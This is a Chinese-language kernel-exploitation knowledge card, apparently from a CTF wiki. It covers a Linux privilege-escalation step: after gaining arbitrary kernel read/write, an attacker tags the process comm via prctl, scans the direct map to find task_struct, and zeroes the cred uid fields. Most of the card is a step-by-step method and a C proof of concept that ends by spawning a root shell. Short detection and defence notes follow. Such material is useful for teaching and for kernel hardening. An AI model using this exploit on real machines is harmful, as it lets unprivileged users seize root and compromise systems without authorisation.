---
id: binary-pwn-kernel-prctl-comm-directmap-scan-cred-zero-lpe
title: 内核任意读写后 prctl 打 comm 标记线性扫描 direct map 定位 task_struct：读 comm 前 real_cred/cred 指针并原地清零 uid..fsgid 提权
type: scenario
domain: binary
path: binary/pwn/kernel
technique: prctl-comm-marker-directmap-scan-cred-zero-lpe
tags:
- kernel
- linux-kernel
- pwn
- task-struct
- comm
- prctl
- cred
- privilege-escalation
- arbitrary-read-write
- direct-map
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1403
  verified_at: '2026-12-20T02:39:38+08:00'
  notes: 已对照原文核对：PR_SET_NAME comm 标记、0xffff880000000000 起 0x1000 步进直扫、comm-0x8/comm-0x10 取 cred/real_cred、cred+4 起 44 字节清零均与原文 EXP 一致；原写法 (cred||0xff00000000000000) 恒真已在卡内注明。PoC 为改写通用版，未实际运行。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-prctl-comm-directmap-scan-cred-zero-lpe/
draft: false
kb_aliases:
- comm 标记扫描 task_struct
- PR_SET_NAME 定位 task_struct
- direct map 扫描 cred
- 清零 cred uid 字段提权
- comm 前 0x8 取 cred 指针
- 任意读写后 cred 提权
- task_struct comm memmem
---

## 一句话结论

已有内核任意地址读写后，先调 `prctl(PR_SET_NAME, "<唯一标记>")` 把当前线程 `task_struct.comm`（16 字节）改成独特字符串；随后从 x86_64 直接映射区起始地址（4.4 内核典型 `0xffff880000000000`）起按 0x1000 步进逐页读取 4 KB 并 `memmem` 搜索该标记，命中处即 `task_struct.comm`；紧挨 comm 之前的两个指针（`comm-0x10` 为 real_cred、`comm-0x8` 为 cred）相等且形如 `0xff..` 内核地址时即为当前进程 cred，最后用任意写把 cred 从 +4 起连续 44 字节（uid、gid、suid、sgid、euid、egid、fsuid、fsgid、securebits 等）清零，`getuid()` 即为 0，拿到 root。

## 原理

- **为什么用 comm 当锚点**：`prctl(PR_SET_NAME)` 把字符串写进调用线程的 `task_struct.comm`（最多 15 字节 + 结尾 NUL，超出静默截断），内容完全由用户决定（亦可通过 `/proc/self/task/[tid]/comm` 查看）。取一个不易重名的标记，在整段内核内存里搜它就能定位自己的 task_struct，不需要 `current_task`、per-cpu 偏移或内核基址。
- **task_struct 落在哪**：`alloc_task_struct_node()` 用 `kmem_cache_alloc_node(task_struct_cachep, ...)` 分配，slab 对象位于物理内存的直接映射区。x86_64 四级页表、4.4 内核 direct map 为 `0xffff880000000000 ~ 0xffffc80000000000` 的 64 TB 区间（`__PAGE_OFFSET_BASE`）；因此对该区间按 0x1000 步进读 0x1000 字节，在缓冲内 `memmem(buf, 0x1000, marker, 16)` 即可命中。
- **从 comm 反推 cred**：4.4 的 `struct task_struct` 中凭据指针紧挨 comm 之前：`... -> ptracer_cred; -> real_cred; -> cred; -> comm[TASK_COMM_LEN];`。因此 `real_cred = *(u64 *)(comm_addr - 0x10)`、`cred = *(u64 *)(comm_addr - 0x8)`；两者相等（未被 overridden）且高字节为 0xff（内核地址）即可确认为当前线程的 cred。
- **为什么清零就能提权**：权限判定读的是 `current->cred` 里的 kuid_t/kgid_t 字段；root 的 uid 是 0，把 uid..fsgid 全写 0 后 `getuid()==0`、VFS 权限检查按 root 通过，即可 `execve("/bin/sh")` 或读 flag。选择“原地清零字段”而不是替换 cred 指针：无需遍历 init_task 找 `init_cred`，也不需要 task_struct 基址，只依赖 comm 与 cred 的相对位置。
- **保留 usage**：cred 第 0 个 dword 是 `atomic_t usage` 引用计数，清零应从 `cred+4` 开始，避免破坏引用计数影响后续释放。按无 `CONFIG_DEBUG_CREDENTIALS` 的 4.4 布局，`cred+4` 起 44 字节恰好覆盖 uid..fsgid（8×4）、securebits 与 cap_inheritable。
- **地址换算**：若任意读写原语的基址是 `ZERO_SIZE_PTR = 0x10`，则 seek 偏移设为 `target - 0x10`；读 0x1000 时 `memmem` 返回的是用户缓冲内指针，保险起见用 `page_addr + (result - buf)` 表示命中地址，再读其中的指针。

## 触发条件

- 已有任意内核地址读写（本卡只讲收尾；入口可为任意 OOB/UAF/逻辑漏洞，例如 [[binary-pwn-kernel-krealloc-negative-size-zero-size-ptr-arbitrary-rw]] 的 krealloc 回绕原语）；
- direct map 基址按内核版本/配置调整：4.4 常见 `0xffff880000000000`，4.14+ 常见 `0xffff888000000000`，开启 `CONFIG_RANDOMIZE_MEMORY` 时随机化，需先获知 `page_offset_base` 或扩大扫描策略；
- task_struct 内 cred 相对 comm 的偏移按目标内核布局确认：无 `CONFIG_DEBUG_CREDENTIALS`、无 randstruct 的 4.4 为 real_cred=comm-0x10、cred=comm-0x8；`CONFIG_RANDSTRUCT` 会改变 cred 内部字段偏移（本卡的清零范围需重新确认）；
- 任意读支持按页读（若只有逐字节读则需换特征或缩小区间）；
- 目标没有会阻止直接改 cred 字段的强完整性/LSM 机制。

## 利用步骤

1. `prctl(PR_SET_NAME, marker)`：marker 为 ≤15 字节唯一字符串（PoC 用 15 字符标记 + NUL 共 16 字节）。
2. `for (addr = 0xffff880000000000; addr < 0xffffc80000000000; addr += 0x1000)`：seek 到 `addr - 0x10`，读 0x1000 字节到 buf，`memmem(buf, 0x1000, marker, 16)`。
3. 命中时取 `cred = *(u64 *)(p - 0x8)`、`real_cred = *(u64 *)(p - 0x10)`（p 为 buf 内指针）；校验 `(cred >> 56) == 0xff` 且 `real_cred == cred`，不满足则继续扫描。注意原写法 `(cred || 0xff00000000000000)` 是逻辑或、恒真，实际应为按位与/高字节判断。
4. 对 `i = 0..43` 向 `cred + 4 + i` 写 1 字节 0（seek 到 `cred - 0x10 + 4 + i` 后写 1 字节），清零 uid..fsgid/securebits 等字段。
5. `getuid()==0` 后 `system("/bin/sh")` 或直接读 `/flag`；当前线程变 root 后 fork/exec 的子进程继承凭据。

## PoC

```c
/* 任意读写 helper：原语基址 data = 0x10 时 index = target - 0x10 */
static void kread(int id, u64 target, void *buf, size_t n) {
    struct seek_args s = { id, target - 0x10, SEEK_SET };
    struct rw_args   r = { id, buf, n };
    ioctl(fd, IOCTL_SEEK_CHANNEL, &s);
    ioctl(fd, IOCTL_READ_CHANNEL, &r);
}
static void kwrite1(int id, u64 target, u8 v) {
    struct seek_args s = { id, target - 0x10, SEEK_SET };
    struct rw_args   w = { id, &v, 1 };
    ioctl(fd, IOCTL_SEEK_CHANNEL,  &s);
    ioctl(fd, IOCTL_WRITE_CHANNEL, &w);
}

char marker[16] = "k33n3lmark12345";        /* 唯一标记，含 NUL 共 16 字节 */
prctl(PR_SET_NAME, marker);

char *buf = malloc(0x1000);
u64 cred = 0, real_cred = 0;
for (u64 addr = 0xffff880000000000ULL; addr < 0xffffc80000000000ULL; addr += 0x1000) {
    kread(id, addr, buf, 0x1000);
    void *p = memmem(buf, 0x1000, marker, 16);
    if (!p) continue;
    cred      = *(u64 *)((char *)p - 0x8);
    real_cred = *(u64 *)((char *)p - 0x10);
    if ((cred >> 56) == 0xff && real_cred == cred) break;   /* 内核指针 + 相等校验 */
}
if (!cred) { puts("[-] not found"); return -1; }

for (int i = 0; i < 44; i++)          /* cred+4 起清零 44 字节，保留 usage */
    kwrite1(id, cred + 4 + i, 0);

if (getuid() == 0) system("/bin/sh");
```

## 变体与关联

- [[binary-pwn-kernel-task-struct-comm-scan-init-cred-lpe]]：同为“comm 标记 → task_struct → cred”，但那条链在 vmemmap 物理页扫描之上用 ptraced 自指针求 task_struct 基址、沿 real_parent 找 init_task，再把 cred/real_cred 换成 init_cred、nsproxy 换 init_nsproxy；本卡是虚拟地址 direct map 线性扫描 + 从 comm 相对偏移直取 cred + 原地清零，不依赖 vmemmap/page_offset_base/ptraced。
- [[binary-pwn-kernel-zerofs-fs-oob-rw-cred-scan-lpe]]：不依赖 comm，按 uid=1000 的重复特征直接扫 cred 并清零。
- [[binary-pwn-kernel-init-pid-ns-idr-radix-tree-task-struct-lookup]]：知道 init_pid_ns 时按 pid 沿 idr/radix tree 确定性地找 task_struct，避免全内存扫描与 comm 唯一性要求。
- 变体：没有任意读时可用内核栈/堆泄露拿 task 地址；清零范围可只覆盖 uid..fsgid 32 字节；只要 euid==0 也可只写 euid/fsuid。
- 边界：direct map 基址随版本与 KASLR 变化需先确认；`CONFIG_RANDSTRUCT` 改变 cred 字段偏移需调试确认；若内核以只读/隔离机制保护 cred 或 LSM 另行校验，则需改走指针替换或其它收尾。

## 检测与防御

- 检测：进程 comm 被设为随机/无意义长串后伴随大量内核内存读取；`/proc/<pid>/comm` 异常；`CONFIG_DEBUG_CREDENTIALS` 在 usage/magic 被破坏时告警（仅改 uid 字段时不一定触发）。
- 防御：根治入口任意读写（校验 ioctl 长度、检查 ZERO_SIZE_PTR、范围检查）；开启 `CONFIG_RANDOMIZE_MEMORY` 增大 direct map 扫描成本；开启 `CONFIG_RANDSTRUCT` 随机化 cred 字段偏移；LSM 对 cred 修改/提权做审计；限制非特权用户访问可疑字符设备。
